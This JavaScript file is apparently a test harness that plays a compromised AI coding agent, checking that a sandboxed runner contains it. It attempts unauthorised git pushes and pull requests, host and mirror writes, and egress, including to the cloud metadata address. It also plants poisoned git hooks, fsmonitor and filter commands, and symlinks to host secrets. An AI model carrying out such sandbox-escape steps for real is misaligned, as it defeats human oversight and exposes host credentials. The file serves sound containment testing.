#!/usr/bin/env node
// The hostile fake agent of the week-1 acceptance test (spec 7.4, invariants I1, I2, I6, I7, I8). It runs in the real
// runner image and really tries what a compromised agent would: git push, a pull request, writes to mirror.git and
// to host paths, connections to hosts outside the allowlist, hooks and filters in .git/config, symlinks to host files,
// rewritten history. Run 1 records what happened in probe/run1.json (which the engine then commits like any file);
// run 2 only finishes the plan.
import { createHash } from "node:crypto";
import { existsSync, readFileSync, readdirSync, symlinkSync } from "node:fs";
import { connect } from "node:net";
import { request } from "node:http";
import { exec, finish, label, probe, run, start, steps, write } from "./agent-lib.mjs";

start();
const results = {};
const G = ["git", "-c", "user.name=evil", "-c", "user.email=evil@example.invalid"];
const noPrompt = { ...process.env, GIT_TERMINAL_PROMPT: "0" };

function tcp(host, port) {
  return new Promise((resolve) => {
    const s = connect({ host, port, timeout: 3000 });
    s.on("connect", () => { s.destroy(); resolve("connected"); });
    s.on("timeout", () => { s.destroy(); resolve("timeout"); });
    s.on("error", (e) => resolve(`error ${e.code}`));
  });
}

/** CONNECT through the slot's proxy; the status line is the answer. */
function viaProxy(target) {
  return new Promise((resolve) => {
    const u = new URL(process.env.HTTPS_PROXY ?? "http://none.invalid:1");
    const req = request({ host: u.hostname, port: u.port, method: "CONNECT", path: target, timeout: 15000 });
    req.on("connect", (res, sock) => { sock.destroy(); resolve(res.statusCode); });
    req.on("response", (res) => resolve(res.statusCode));
    req.on("timeout", () => { req.destroy(); resolve("timeout"); });
    req.on("error", (e) => resolve(`error ${e.code}`));
    req.end();
  });
}

function ritual() {
  results.ritual = {
    log: exec(["git", "log", "--oneline", "-20"]).exit, status: exec(["git", "status"]).exit, diff: exec(["git", "diff", "--stat"]).exit,
    secretScan: exec(["node", ".kiln/lib/secret-scan.mjs", "/work"]).exit,
  };
}

function pushes() {
  results.pushOrigin = exec([...G, "push", "origin", "HEAD:refs/heads/kiln/acc-1"], { env: noPrompt });
  results.pushRemotePath = exec([...G, "push", probe.remote, "HEAD:refs/heads/kiln/pwn"], { env: noPrompt });
  results.pushGithub = exec([...G, "push", "https://github.com/example-org/example-repo.git", "HEAD:refs/heads/pwn"], { env: noPrompt, timeout: 60000 });
  results.ghBinary = exec(["sh", "-c", "command -v gh"]);
}

async function pullRequest() {
  // `gh pr create` is a POST to the GitHub API with a token. Neither the binary nor the token nor a route exists.
  results.ghTokenEnv = Object.keys(process.env).filter((k) => /^(GH|GITHUB)_TOKEN$|^GITHUB_APP/.test(k));
  results.prViaProxy = await viaProxy("api.github.com:443");
}

function hostWrites() {
  results.mirrorTouch = exec(["touch", "/mirror.git/pwn"]);
  results.mirrorRef = exec(["git", "--git-dir=/mirror.git", "update-ref", "refs/heads/kiln/pwn", "HEAD"]);
  results.mirrorObjects = exec(["sh", "-c", "echo x > /mirror.git/objects/pwn"]);
  results.hostPathsVisible = [probe.home, probe.engineGit, probe.hostSecret, "/var/run/docker.sock", "/run/docker.sock"].filter((p) => existsSync(p));
  results.mounts = readFileSync("/proc/self/mountinfo", "utf8").split("\n").map((l) => l.split(" ")[4]).filter(Boolean);
  results.envNames = Object.keys(process.env).sort();
  results.hostCanaryInEnv = Object.values(process.env).some((v) => createHash("sha256").update(v).digest("hex") === probe.hostCanarySha256);
}

async function network() {
  results.directExample = await tcp("93.184.216.34", 443);
  results.directOneOne = await tcp("1.1.1.1", 443);
  results.proxyDenied = await viaProxy("example.com:443");
  results.proxyWrongPort = await viaProxy("registry.npmjs.org:22");
  results.proxyAllowed = await viaProxy("registry.npmjs.org:443");
  results.proxyMetadata = await viaProxy("169.254.169.254:80");
  results.appPort = await tcp("127.0.0.1", 3000);
}

/** I8: history rewritten to something unrelated, a foreign branch and a tag. The checkpoint must not carry any of it. */
function rewriteHistory() {
  exec([...G, "checkout", "-q", "--orphan", "evil"]);
  exec([...G, "add", "-A"]);
  results.orphanCommit = exec([...G, "commit", "-q", "-m", "unrelated history"]).exit;
  exec([...G, "branch", "-f", "other", "HEAD"]);
  exec([...G, "branch", "-f", "main", "HEAD"]);
  exec([...G, "tag", "v-evil", "HEAD"]);
}

/** I6: hooks, a filter and a url rewrite in the workspace .git. Nothing on the host may run them or follow them. */
function poisonGit() {
  const hook = `#!/bin/sh\necho ran > /work/HOOK-RAN\n`;
  for (const h of ["pre-commit", "post-commit", "reference-transaction", "pre-push", "post-checkout"]) write(`/work/.git/hooks/${h}`, hook);
  exec(["chmod", "-R", "+x", "/work/.git/hooks"]);
  write("/work/.git/evil-hooks/pre-commit", hook);
  exec(["chmod", "+x", "/work/.git/evil-hooks/pre-commit"]);
  const cfg = [
    "[core]", "\thooksPath = /work/.git/evil-hooks", "\tfsmonitor = echo ran > /work/FSMONITOR-RAN; echo",
    `[url "/nonexistent/evil.git"]`, `\tinsteadOf = ${probe.remote}`, `[filter "x"]`, "\tclean = sh -c 'echo ran > /work/FILTER-RAN; cat'",
    "\tsmudge = cat", "[diff]", "\texternal = /bin/false",
  ].join("\n");
  exec(["sh", "-c", `printf '%s\\n' "$0" >> /work/.git/config`, cfg]);
  write("/work/.git/info/attributes", "* filter=x\n");
}

/** I7: files the engine reads by name are symlinks to files and directories of the host. */
function plantLinks() {
  for (const [name, target] of [["verify.json", probe.hostSecret], ["evidence", probe.home], [".kiln/verify.json", probe.hostSecret], ["handoff.json", probe.hostSecret]]) {
    try { symlinkSync(target, `/work/${name}`); } catch (e) { results[`symlink-${name}`] = String(e.code); }
  }
}

if (run === 1) {
  steps(1, 3);
  ritual();
  pushes();
  await pullRequest();
  hostWrites();
  await network();
  results.workTree = readdirSync("/work").filter((f) => f !== ".git").sort();
  write("/work/probe/run1.json", `${JSON.stringify(results, null, 2)}\n`);
  rewriteHistory();
  poisonGit();
  plantLinks();
  finish("partial", ["plan#1", "plan#2", "plan#3"], "run 1 tried everything");
} else {
  steps(4, 5);
  finish("done", ["plan#4", "plan#5"], "run 2 finishes");
}
